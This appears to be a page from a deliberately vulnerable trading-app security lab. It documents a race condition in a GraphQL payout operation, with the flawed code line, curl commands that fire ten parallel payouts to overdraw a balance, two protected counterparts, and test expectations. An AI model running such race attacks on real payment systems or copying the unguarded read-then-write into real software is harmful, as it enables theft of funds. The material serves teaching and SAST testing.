<a id="logic-002"></a>
# LOGIC-002 — `payout`: the balance is read, then written

*Part of [`LOGIC` — business-logic flaws](README.md).*

<a id="logic-002-agent"></a>
## LOGIC-002 — agent reference

- **Source:** `apps/trading/src/wallets/payout.resolver.ts`
- **Operation:** GraphQL `payout(amount: Decimal!)`, a signed-in user.
- **Sink:** the balance read by `findOneBy` and written further down by a separate `update`, with nothing between the two.
- **Flow:** `findOneBy(balance)` → … → `update(balance - amount)`: between the two statements any number of payouts run.
- **Counterparts:** `apps/trading/src/wallets/withdraw.resolver.ts` (`withdraw`: one conditional update per change, the affected rows checked), `apps/trading/src/internal/internal.controller.ts` (`POST /internal/wallets/withdraw`: one transaction with `SELECT … FOR UPDATE`).
- **Tests:** `apps/trading/test/scenarios/logic.int-spec.ts`.
- **Expected finding:** CWE-367, SAST, on `apps/trading/src/wallets/payout.resolver.ts`. A SAST tool must report a balance checked in one statement and changed in another. A report on the protected counterparts for this CWE is a false positive.

<a id="logic-002-student"></a>
## LOGIC-002 — student guide

The operation reads the balance, decides whether it covers the amount, and writes the new balance in a second statement. Between the read and the write, any number of other payouts run, and each of them reads the same balance the first one did. Each is told the money is there, and each writes its own subtraction; the ledger, which every payout appends to, keeps the truth.

The line (`apps/trading/src/wallets/payout.resolver.ts`):

```ts
// LOGIC-002 / CWE-367: the balance is read here and written below; between the two, any number of other payouts run
const wallet = await this.dataSource.getRepository(WalletEntity).findOneBy({ userId: caller, asset: 'USD' });
```

<a id="logic-002-exploit"></a>
## LOGIC-002 — exploit lab

Run on 2026-11-28 against the whole lab on the port set 4600, 4601 to 4603, 4611, 4612, after a reset. `log002.json` holds the variables `{"amount": "500.00"}`. Ten parallel payouts of 500.00 out of Erin's 500.00:

```console
$ seq 10 | xargs -P 10 -I{} curl -s $URL/graphql -H 'content-type: application/json' \
    -H "authorization: Bearer $E" -d @log002.json -o /dev/null -w "%{http_code} "
200 200 200 200 200 200 200 200 200 200
```

All ten were answered. Erin's ledger afterwards, the withdrawals counted and summed:

```console
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $E" \
    -d '{"query":"{ ledger { asset amount kind } }"}' \
    | jq -c '[.data.ledger[] | select(.kind == "WITHDRAWAL")] | {withdrawals: length, sum: (map(.amount | tonumber) | add)}'
{"withdrawals":10,"sum":-5000}
```

And her dollar balance:

```console
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $E" \
    -d '{"query":"{ wallet { asset balance } }"}' | jq -c '.data.wallet[] | select(.asset == "USD")'
{"asset":"USD","balance":"-1500.00"}
```

Five thousand dollars were paid out of a balance of five hundred, and the balance ended below zero. The balance itself is whichever write landed last, each computed from a read some of the others had already made stale: it differs from one run to the next (an earlier run of the same ten ended at −2500.00). The ledger does not: ten withdrawals, minus five thousand.

**Counterpart 1 — `withdraw`, ten parallel.** One conditional `UPDATE … WHERE balance + ? >= 0`, the affected rows checked. `log002w.json` holds the same variables, with the `withdraw` mutation; each answer is kept in a file of its own:

```console
$ seq 10 | xargs -P 10 -I{} curl -s $URL/graphql -H 'content-type: application/json' \
    -H "authorization: Bearer $E" -d @log002w.json -o answer-{}.json
$ jq -c 'if .errors then {errors: [.errors[].extensions.code]} else .data end' answer-*.json | sort | uniq -c
   9 {"errors":["CONFLICT"]}
   1 {"withdraw":[{"asset":"BTC","balance":"0.00000000"},{"asset":"DOGE","balance":"0.00000000"},{"asset":"ETH","balance":"0.00000000"},{"asset":"SOL","balance":"0.00000000"},{"asset":"USD","balance":"0.00"},{"asset":"XRP","balance":"0.00000000"}]}
```

One answered, nine refused `CONFLICT`. The same two readings as above answer `{"withdrawals":1,"sum":-500.00}` and `{"asset":"USD","balance":"0.00"}`: one withdrawal, balance 0.00.

**Counterpart 2 — `POST /internal/wallets/withdraw`, ten parallel.** One transaction with `SELECT … FOR UPDATE`:

```console
$ seq 10 | xargs -P 10 -I{} curl -s -o answer-{}.json -w "%{http_code} " $URL/internal/wallets/withdraw \
    -H 'content-type: application/json' -H "authorization: Bearer $E" -d '{"amount":"500.00"}'
400 200 400 400 400 400 400 400 400 400
$ jq -c . answer-*.json | sort | uniq -c
   9 {"message":"The USD balance is below 500.00","error":"Bad Request","statusCode":400}
   1 {"wallets":[{"id":"26","userId":"u-erin","asset":"BTC","balance":"0.00000000"},{"id":"30","userId":"u-erin","asset":"DOGE","balance":"0.00000000"},{"id":"27","userId":"u-erin","asset":"ETH","balance":"0.00000000"},{"id":"28","userId":"u-erin","asset":"SOL","balance":"0.00000000"},{"id":"25","userId":"u-erin","asset":"USD","balance":"0.00"},{"id":"29","userId":"u-erin","asset":"XRP","balance":"0.00000000"}]}
```

One answered, nine refused, and again `{"withdrawals":1,"sum":-500.00}` and `{"asset":"USD","balance":"0.00"}`. Which of the ten is answered is the interleaving's; the counts are not.

<a id="logic-002-safe"></a>
## LOGIC-002 — vulnerable and protected

| | Operation | What it does with the same ten requests |
| --- | --- | --- |
| Vulnerable | `payout(amount)` | Each request reads a balance the others have not yet written and subtracts from it: ten payouts of 500.00 leave, five thousand out of five hundred |
| Counterpart 1 | `withdraw(amount)` | One conditional update per change, `UPDATE … WHERE balance + ? >= 0`, the affected rows checked: the first takes the balance to zero, the other nine change no row and answer `CONFLICT` |
| Counterpart 2 | `POST /internal/wallets/withdraw` | One transaction holding `SELECT … FOR UPDATE` on the row: the first takes the balance to zero, the other nine read zero and answer 400, `The USD balance is below 500.00` |

**Scoped claim.** Each counterpart defeats this flaw for identical input: the ten concurrent payouts that leave five thousand dollars paid out of a five-hundred-dollar balance through `payout` pay out five hundred through either counterpart, once, whatever the order the requests arrive in. The claim is not that one conditional update makes every wallet operation safe against every race; only that these ten requests cannot overdraw this balance through them.

<a id="logic-002-tests"></a>
## LOGIC-002 — tests

`apps/trading/test/scenarios/logic.int-spec.ts`, describe `LOGIC-002 — ten parallel payouts out of five hundred dollars`. Ten requests of the same amount, fired with `Promise.all`, and the end state asserted:

- **The exploit:** the ten payouts are all answered: five thousand paid out of five hundred. The ledger holds ten withdrawals summing to −5000.
- **Counterpart 1:** the GraphQL counterpart answers once and refuses nine: one conditional update. The nine carry `CONFLICT`; the balance is 0.00 and the ledger one withdrawal.
- **Counterpart 2:** the REST counterpart answers once and refuses nine: one transaction, `FOR UPDATE`. The nine answer 400; the balance is 0.00 and the ledger one withdrawal.

The collection `postman/trading/vuln-nestjs.trading.postman_collection.json` carries the request `LOGIC-002 ten parallel payouts pay five thousand out of five hundred`.
